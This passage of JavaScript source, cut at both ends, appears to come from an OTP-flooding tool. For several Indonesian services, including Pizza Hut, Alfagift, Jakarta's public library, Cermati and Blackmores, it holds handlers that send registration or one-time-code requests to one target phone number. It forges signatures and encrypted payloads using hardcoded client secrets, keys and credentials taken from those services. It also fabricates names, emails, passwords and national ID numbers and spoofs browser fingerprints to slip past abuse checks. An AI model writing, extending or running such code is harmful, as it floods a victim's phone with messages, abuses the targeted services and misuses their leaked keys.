                    const randomStr = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    const email = 'user' + randomStr + '@gmail.com';
                    const name = 'user' + Array.from({ length: 5 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');

                    const staticKey = '952Smyxue8SUDjoneqH3';
                    const rawString = `v3/user/signup/phone+62${phoneForSig}IDR${staticKey}`;
                    const encoder = new TextEncoder();
                    const hashBuffer = await crypto.subtle.digest('SHA-256', encoder.encode(rawString));
                    const signature = Array.from(new Uint8Array(hashBuffer)).map(b => b.toString(16).padStart(2, '0')).join('');

                    return fetchApi('https://api-pluang.pluang.com/api/v3/user/signup/phone', {
                        method: 'POST',
                        headers: {
                            'authority': 'api-pluang.pluang.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://trade.pluang.com',
                            'referer': 'https://trade.pluang.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-device-id': deviceId,
                            'x-firebase-app-instance-id': firebaseId,
                            'x-language-code': 'id',
                            'x-platform': 'desktop-web',
                            'x-request-id': requestId
                        },
                        body: JSON.stringify({
                            name: name,
                            email: email,
                            phone: formattedPhone,
                            signature: signature,
                            referral: '',
                            messageMedium: 'WHATSAPP_MESSAGE'
                        })
                    });
                }, (data) => data?.statusCode === 200)
            },

            // PIZZA HUT
            {
                name: 'PIZZA HUT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }


                    const clientId = 'b39773b0-435b-4f41-80e9-163eef20e0ab';
                    const secretKey = 'qCDXXjrx4oJBILESieykMyQ7n5UZtrjc';

                    const randomStr = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    const email = 'user' + randomStr + '@gmail.com';
                    const firstName = Array.from({ length: 7 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    const lastName = Array.from({ length: 6 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');

                    const encoder = new TextEncoder();

                    async function generateSignature(payload) {
                        const sortedPayload = JSON.stringify(payload, Object.keys(payload).sort());
                        const hash1Buffer = await crypto.subtle.digest('SHA-256', encoder.encode(sortedPayload));
                        const hash1 = Array.from(new Uint8Array(hash1Buffer)).map(b => b.toString(16).padStart(2, '0')).join('');
                        const hash2Buffer = await crypto.subtle.digest('SHA-256', encoder.encode(hash1 + secretKey));
                        return Array.from(new Uint8Array(hash2Buffer)).map(b => b.toString(16).padStart(2, '0')).join('');
                    }

                    const registerPayload = {
                        email: email,
                        first_name: firstName,
                        last_name: lastName,
                        phone: formattedPhone
                    };
                    const signature = await generateSignature(registerPayload);

                    const registerResp = await fetchApi('https://api-prod.pizzahut.co.id/customer/v5/customer/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://www.pizzahut.co.id',
                            'referer': 'https://www.pizzahut.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-channel': '2',
                            'x-client-id': clientId,
                            'x-device-id': 'web',
                            'x-device-type': 'MOBILE',
                            'x-lang': 'en',
                            'x-platform': 'WEBMOBILE',
                            'x-signature': signature
                        },
                        body: JSON.stringify(registerPayload)
                    });

                    const registerData = await registerResp.json();
                    const key = registerData?.data?.key;

                    if (!key) {
                        throw new Error('Register failed: key not found');
                    }

                    return fetchApi('https://api-prod.pizzahut.co.id/customer/v1/customer/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.pizzahut.co.id',
                            'referer': 'https://www.pizzahut.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-channel': '2',
                            'x-client-id': clientId,
                            'x-device-id': 'web',
                            'x-device-type': 'MOBILE',
                            'x-lang': 'en',
                            'x-platform': 'WEBMOBILE'
                        },
                        body: JSON.stringify({ key: key, type: 1 })
                    });
                }, (data) => data?.code === 200)
            },

            // ALFAGIFT
            {
                name: 'ALFAGIFT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else {
                        formattedPhone = '62' + raw;
                    }


                    const phoneDisplay = '0' + formattedPhone.substring(2);
                    const deviceId = '6f2d98c180d875769f04311b2ecc3f3f';
                    const fingerprint = '2k/H9IeydTQVI2vm3Vi0f9vY6kwyKuE5i/pkZzkrdqiAlDOcy4aYJxX9GrrPGbI4';
                    const PASSPHRASE = 'm4p1-W3bc0mm-4lf@giFt-3ncRyp-022';
                    const IV = 'm4p1-4lf@giFt-1v';

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const fetchResp = await fetchApi('https://rws.alfagift.id/v1/fetch', {
                        method: 'POST',
                        headers: {
                            'authority': 'rws.alfagift.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': 'Bearer',
                            'content-type': 'application/json',
                            'origin': 'https://captcha-webview.alfagift.id',
                            'referer': 'https://captcha-webview.alfagift.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            phoneNumber: phoneDisplay,
                            deviceId: deviceId,
                            ponta: '',
                            action: '',
                            counter: 0
                        })
                    });

                    const fetchData = await fetchResp.json();
                    const bearerToken = fetchData?.data || '';

                    const counterPayload = { phoneNumber: phoneDisplay, deviceId: deviceId, ponta: '', action: '', counter: 0 };
                    await fetchApi('https://rws.alfagift.id/v1/captcha/counter', {
                        method: 'POST',
                        headers: {
                            'authority': 'rws.alfagift.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': `Bearer ${bearerToken}`,
                            'content-type': 'application/json',
                            'origin': 'https://captcha-webview.alfagift.id',
                            'referer': 'https://captcha-webview.alfagift.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify(counterPayload)
                    });

                    await fetchApi('https://rws.alfagift.id/v1/captcha/flag/save', {
                        method: 'POST',
                        headers: {
                            'authority': 'rws.alfagift.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': `Bearer ${bearerToken}`,
                            'content-type': 'application/json',
                            'origin': 'https://captcha-webview.alfagift.id',
                            'referer': 'https://captcha-webview.alfagift.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify(counterPayload)
                    });

                    const trxid4 = String(Date.now()).slice(-10);
                    await fetchApi('https://webcommerce-gw.alfagift.id/v1/account/member/check', {
                        method: 'POST',
                        headers: {
                            'authority': 'webcommerce-gw.alfagift.id',
                            'accept': 'application/json',
                            'accept-language': 'id',
                            'content-type': 'application/json',
                            'devicemodel': 'chrome',
                            'devicetype': 'Web',
                            'fingerprint': fingerprint,
                            'latitude': '0',
                            'longitude': '0',
                            'origin': 'https://alfagift.id',
                            'referer': 'https://alfagift.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'trxid': trxid4,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            login: phoneDisplay,
                            loginType: 'mobile',
                            password: '',
                            requestPosition: 'CHECK'
                        })
                    });

                    const plaintextData = {
                        action: 'REGISTER',
                        mobileNumber: phoneDisplay,
                        type: 1,
                        autoSwitchSendWaSms: true
                    };
                    const plaintext = JSON.stringify(plaintextData);

                    const key = new TextEncoder().encode(PASSPHRASE.slice(0, 32));
                    const iv = new TextEncoder().encode(IV.slice(0, 16));
                    const cryptoKey = await crypto.subtle.importKey('raw', key, { name: 'AES-CBC' }, false, ['encrypt']);
                    const encoded = new TextEncoder().encode(plaintext);
                    const padded = new Uint8Array(encoded.length + (16 - encoded.length % 16));
                    padded.set(encoded);
                    for (let i = encoded.length; i < padded.length; i++) padded[i] = 16 - (encoded.length % 16);

                    const encrypted = await crypto.subtle.encrypt({ name: 'AES-CBC', iv }, cryptoKey, padded);
                    const encryptedData = btoa(String.fromCharCode(...new Uint8Array(encrypted)));

                    const trxid5 = String(Date.now()).slice(-10);
                    return fetchApi('https://webcommerce-gw.alfagift.id/v1/otp/request', {
                        method: 'POST',
                        headers: {
                            'authority': 'webcommerce-gw.alfagift.id',
                            'accept': 'application/json',
                            'accept-language': 'id',
                            'content-type': 'application/json',
                            'devicemodel': 'chrome',
                            'devicetype': 'Web',
                            'fingerprint': fingerprint,
                            'latitude': '0',
                            'longitude': '0',
                            'origin': 'https://alfagift.id',
                            'referer': 'https://alfagift.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'token': 'undefined',
                            'trxid': trxid5,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({ data: encryptedData })
                    });
                }, (data) => data?.status?.code === '00')
            },

            // PKU MAYONG
            {
                name: 'PKU MAYONG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }


                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let csrfToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getResp = await fetchApi('https://reservasi.pkumayong.com/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfMatch = html.match(/<input[^>]*id="a"[^>]*value="([^"]+)"/);
                    if (!csrfMatch) {
                        csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    }
                    if (!csrfMatch) {
                        const xsrfMatch = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
                        if (xsrfMatch) csrfToken = xsrfMatch[1];
                    } else {
                        csrfToken = csrfMatch[1];
                    }

                    const formData = new URLSearchParams();
                    formData.append('_token', csrfToken);
                    formData.append('nohp', formattedPhone);

                    return fetchApi('https://reservasi.pkumayong.com/reqOTP', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://reservasi.pkumayong.com',
                            'referer': 'https://reservasi.pkumayong.com/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.success === true)
            },

            // SOBATWARUNG
            {
                name: 'SOBATWARUNG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }


                    return fetchApi('https://sobatwarung.id/api/auth/otp/send', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'referer': 'https://sobatwarung.id/daftar?plan=Basic',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({ phone: formattedPhone })
                    });
                }, (data) => data?.ok === true)
            },

            // JOGJAKITA (2)
            {
                name: 'JOGJAKITA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (!raw.startsWith('0')) {
                        formattedPhone = '0' + raw;
                    } else {
                        formattedPhone = raw;
                    }

                    const userAgents = [
                        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.163 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 12; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.5993.111 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.230 Mobile Safari/537.36'
                    ];
                    const userAgent = userAgents[Math.floor(Math.random() * userAgents.length)];

                    const tokenResp = await fetchApi('https://aci-user.bmsecure.id/oauth/token', {
                        method: 'POST',
                        headers: {
                            'Authorization': 'Basic OGVjMzFmODctOTYxYS00NTFmLThhOTUtNTBlMjJlZGQ2NTUyOjdlM2Y1YTdlLTViODYtNGUxNy04ODA0LWQ3NzgyNjRhZWEyZQ==',
                            'Content-Type': 'application/x-www-form-urlencoded',
                            'User-Agent': userAgent
                        },
                        body: 'grant_type=client_credentials&uuid=00000000-0000-0000-0000-000000000000&id_user=0&id_kota=0&location=0.0%2C0.0&via=jogjakita_user&version_code=521&version_name=6.12.1'
                    });

                    const tokenData = await tokenResp.json();
                    const authToken = tokenData?.access_token;

                    const codex = (length) => {
                        return Array.from({ length }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    };

                    return fetchApi('https://aci-user.bmsecure.id/v2/user/signin-otp/wa/send', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json; charset=UTF-8',
                            'Authorization': `Bearer ${authToken}`,
                            'User-Agent': userAgent
                        },
                        body: JSON.stringify({
                            phone_user: formattedPhone,
                            primary_credential: {
                                device_id: '',
                                fcm_token: '',
                                id_kota: 0,
                                id_user: 0,
                                location: '0.0,0.0',
                                uuid: '',
                                version_code: '521',
                                version_name: '6.12.1',
                                via: 'jogjakita_user'
                            },
                            uuid: `00000000-4c22-250d-3006-9a465f072739${codex(8)}`,
                            version_code: '521',
                            version_name: '6.12.1',
                            via: 'jogjakita_user'
                        })
                    });
                }, (data) => String(data?.rc) === '200')
            },

            // JAKLITERA
            {
                name: 'JAKLITERA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneNumber;
                    if (raw.startsWith('0')) {
                        phoneNumber = '62' + raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        phoneNumber = raw;
                    } else {
                        phoneNumber = '62' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';
                    let csrfToken = '';
                    let hiddenToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const nama = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    const username = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789' [Math.floor(Math.random() * 36)]).join('');
                    const email = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('') + '@gmail.com';
                    const nik = Array.from({ length: 16 }, () => '0123456789' [Math.floor(Math.random() * 10)]).join('');
                    const password = generateRandomPassword();

                    const getResp = await fetchApi('https://perpustakaan.jakarta.go.id/register', {
                        headers: {
                            'authority': 'perpustakaan.jakarta.go.id',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'user-agent': userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"'
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();

                    let csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (csrfMatch) csrfToken = csrfMatch[1];

                    let tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (tokenMatch) hiddenToken = tokenMatch[1];

                    if (!csrfToken) csrfToken = hiddenToken;
                    if (!hiddenToken) hiddenToken = csrfToken;
                    if (!csrfToken) csrfToken = 'T6PqQAML3C0RPL1fWl4mjZYZ6RNYkiQJC81nVp7Q';

                    const formData = new URLSearchParams();
                    formData.append('_token', hiddenToken);
                    formData.append('no_identitas', nik);
                    formData.append('name', nama);
                    formData.append('nationality_type', 'WNI');
                    formData.append('country_id', '1');
                    formData.append('no_telepon', phoneNumber);
                    formData.append('email', email);
                    formData.append('username', username);
                    formData.append('password', password);
                    formData.append('password_confirmation', password);
                    formData.append('disclaimer', 'on');
                    formData.append('otp_sent_via', 'whatsapp');

                    return fetchApi('https://perpustakaan.jakarta.go.id/register', {
                        method: 'POST',
                        headers: {
                            'authority': 'perpustakaan.jakarta.go.id',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://perpustakaan.jakarta.go.id',
                            'referer': 'https://perpustakaan.jakarta.go.id/register',
                            'user-agent': userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.success === true)
            },

            // CERMATI INVEST
            {
                name: 'CERMATI INVEST',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const mainResp = await fetchApi('https://invest.cermati.com/mulai-investasi?target=', {
                        headers: {
                            'authority': 'invest.cermati.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://invest.cermati.com/saham',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(mainResp);

                    await fetchApi(`https://invest.cermati.com/api/v2/otp/check-otp-blocked?mobilePhone=${formattedPhone}`, {
                        headers: {
                            'authority': 'invest.cermati.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://invest.cermati.com/mulai-investasi?target=',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        }
                    });

                    return fetchApi('https://invest.cermati.com/api/v2/otp/request-by-token?target=', {
                        method: 'POST',
                        headers: {
                            'authority': 'invest.cermati.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://invest.cermati.com',
                            'referer': 'https://invest.cermati.com/mulai-investasi?target=',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            action: 'register',
                            captcha: '',
                            identifier: formattedPhone,
                            method: 'whatsapp'
                        })
                    });
                }, (data) => data?.success === true)
            },

            // BUKUAKU
            {
                name: 'BUKUAKU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const nama = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    const password = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789' [Math.floor(Math.random() * 62)]).join('') + '!';
                    const birthYear = String(Math.floor(Math.random() * 41) + 1970);
                    const provinceId = [3, 5, 7, 9, 11][Math.floor(Math.random() * 5)];
                    const cityId = Math.floor(Math.random() * 100) + 1;

                    await fetchApi('https://bukuaku.id/base/check_user', {
                        method: 'POST',
                        headers: {
                            'authority': 'bukuaku.id',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://bukuaku.id',
                            'referer': 'https://bukuaku.id/id/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({ phone: formattedPhone })
                    });

                    return fetchApi('https://bukuaku.id/base/register', {
                        method: 'POST',
                        headers: {
                            'authority': 'bukuaku.id',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://bukuaku.id',
                            'referer': 'https://bukuaku.id/id/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            name: nama,
                            birth_year: birthYear,
                            role: 'parent',
                            password: password,
                            password_confirmation: password,
                            trial_code: null,
                            phone: formattedPhone,
                            province_id: provinceId,
                            city_id: cityId,
                            otp_type: 'WA'
                        })
                    });
                }, (data) => data?.access_token !== undefined)
            },

            // BABYHAPPY
            {
                name: 'BABYHAPPY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneRegister;
                    if (raw.startsWith('62')) {
                        phoneRegister = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        phoneRegister = raw;
                    } else {
                        phoneRegister = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const nama = Array.from({ length: Math.floor(Math.random() * 4) + 5 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');
                    const kondisi = ['SEDANG_HAMIL', 'SEDANG_HAMIL', 'SEDANG_HAMIL'][Math.floor(Math.random() * 3)];
                    const usiaHamil = Math.floor(Math.random() * 9) + 1;
                    const provinsiList = ['SUMATERA_UTARA', 'JAWA_BARAT', 'JAWA_TENGAH', 'JAWA_TIMUR', 'DKI_JAKARTA', 'BANTEN', 'BALI'];
                    const provinsi = provinsiList[Math.floor(Math.random() * provinsiList.length)];

                    const getResp = await fetchApi('https://club.babyhappydiapers.com/registration/form', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://club.babyhappydiapers.com/api/registration/new', {
                        method: 'POST',
                        headers: {
                            'authority': 'club.babyhappydiapers.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id-ID,id;q=0.9',
                            'content-type': 'application/json',
                            'origin': 'https://club.babyhappydiapers.com',
                            'referer': 'https://club.babyhappydiapers.com/registration/form',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            nama_lengkap: nama,
                            kondisi_ibu: kondisi,
                            usia_kehamilan: usiaHamil,
                            provinsi: provinsi,
                            privacy: true,
                            subscribe: true,
                            referral: '',
                            phone: phoneRegister,
                            refSource: null
                        })
                    });
                }, (data) => data?.success === true)
            },

            // BLACKMORES
            {
                name: 'BLACKMORES',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const getDateTimeTick = () => {
                        const epochTicks = 621355968000000000;
                        return String(epochTicks + (Date.now() * 10000));
                    };

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getResp = await fetchApi('https://loyalty.blackmores.co.id/register?qr=BM240913pZkG', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': 'id-ID,id;q=0.9',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    const datetimeTick = getDateTimeTick();

                    return fetchApi('https://loyalty.blackmores.co.id/api/v1/notification/sendotp', {
                        method: 'POST',
                        headers: {
                            'authority': 'loyalty.blackmores.co.id',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id-ID,id;q=0.9',
                            'applicationbrand': '0',
                            'applicationchannel': '613101',
                            'applicationstoreid': '0',
                            'content-type': 'application/json',
                            'datetimetick': datetimeTick,
                            'origin': 'https://loyalty.blackmores.co.id',
                            'referer': 'https://loyalty.blackmores.co.id/register?qr=BM240913pZkG',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            UniqueID: formattedPhone,
                            OtpType: '119103',
                            NotifType: '109104',
                            OtpDigit: 6
                        })
                    });
                }, (data) => data?.status?.code === 200)
            },

            // CMKCLUB
            {
                name: 'CMKCLUB',
                handler: createApiHandler(async () => {
